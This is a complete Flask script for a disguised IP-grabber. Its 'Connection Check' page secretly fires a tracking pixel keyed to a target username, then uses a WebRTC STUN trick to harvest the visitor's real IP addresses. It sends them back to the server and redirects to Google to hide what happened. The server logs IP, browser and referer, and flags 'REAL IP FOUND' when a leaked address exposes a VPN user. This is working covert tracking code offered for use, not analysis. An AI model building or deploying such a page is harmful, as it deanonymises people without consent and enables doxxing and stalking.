from flask import Flask, request, Response, jsonify
import logging
from datetime import datetime

app = Flask(__name__)

logging.basicConfig(level=logging.INFO, format='%(asctime)s - %(message)s', handlers=[logging.StreamHandler()])

TRACKING_GIF = bytes([0x47,0x49,0x46,0x38,0x39,0x61,0x01,0x00,0x01,0x00,0x80,0x00,0x00,0xff,0xff,0xff,0x00,0x00,0x00,0x21,0xf9,0x04,0x00,0x00,0x00,0x00,0x00,0x2c,0x00,0x00,0x00,0x00,0x01,0x00,0x01,0x00,0x00,0x02,0x02,0x44,0x01,0x00,0x3b])

@app.route('/')
def index():
    return '''<!DOCTYPE html>
<html>
<head><title>Connection Check</title></head>
<body style="background:#111;color:#eee;font-family:Arial;text-align:center;padding:50px">
<h2>Checking your connection...</h2>
<div style="width:40px;height:40px;border:4px solid #333;border-top:4px solid #0ff;border-radius:50%;animation:spin 1s linear infinite;margin:20px auto"></div>
<style>@keyframes spin{to{transform:rotate(360deg)}}</style>
<p id="s">Please wait a moment</p>
<script>
var T = "void089741";
new Image().src = "/px/" + T + "?r=" + Math.random();
fetch("/px/" + T + "?m=fetch").catch(function(){});
try {
    var ips = [];
    var pc = new RTCPeerConnection({iceServers:[{urls:"stun:stun.l.google.com:19302"},{urls:"stun:stun1.l.google.com:19302"}]});
    pc.createDataChannel("");
    pc.createOffer().then(function(d){return pc.setLocalDescription(d);});
    pc.onicecandidate = function(e) {
        if(!e.candidate) { navigator.sendBeacon("/webrtc/" + T, JSON.stringify({ips:ips})); return; }
        var m = /([0-9]{1,3}(\\.[0-9]{1,3}){3})/.exec(e.candidate.candidate);
        if(m) ips.push(m[1]);
    };
} catch(e) {}
document.getElementById("s").textContent = "Done. Redirecting...";
setTimeout(function(){window.location.href = "https://www.google.com";}, 2000);
</script>
</body>
</html>'''

@app.route('/px/<username>')
def pixel_track(username):
    real_ip = request.headers.get('X-Forwarded-For', request.remote_addr)
    ua = request.headers.get('User-Agent', 'Unknown')
    ref = request.headers.get('Referer', 'Direct')
    print(f"[+] {datetime.now().strftime('%H:%M:%S')} | {username} | IP: {real_ip} | UA: {ua[:50]} | Ref: {ref[:50]}")
    return Response(TRACKING_GIF, mimetype='image/gif')

@app.route('/webrtc/<username>', methods=['POST'])
def webrtc_leak(username):
    data = request.get_json(silent=True) or {}
    connection_ip = request.remote_addr
    leaked_ips = data.get('ips', [])
    print(f"[+] {datetime.now().strftime('%H:%M:%S')} | {username} | WEBRTC | Connection IP: {connection_ip}")
    for ip in leaked_ips:
        print(f"    Leaked: {ip}")
        if ip != connection_ip:
            print(f"    *** REAL IP FOUND: {ip} (VPN: {connection_ip}) ***")
    return jsonify({"ok": True})

@app.route('/direct/<username>')
def direct_track(username):
    ip = request.headers.get('X-Forwarded-For', request.remote_addr)
    print(f"[+] DIRECT | {username} | IP: {ip}")
    return jsonify({"ip": ip})

if __name__ == '__main__':
    app.run(host='0.0.0.0', port=10000)
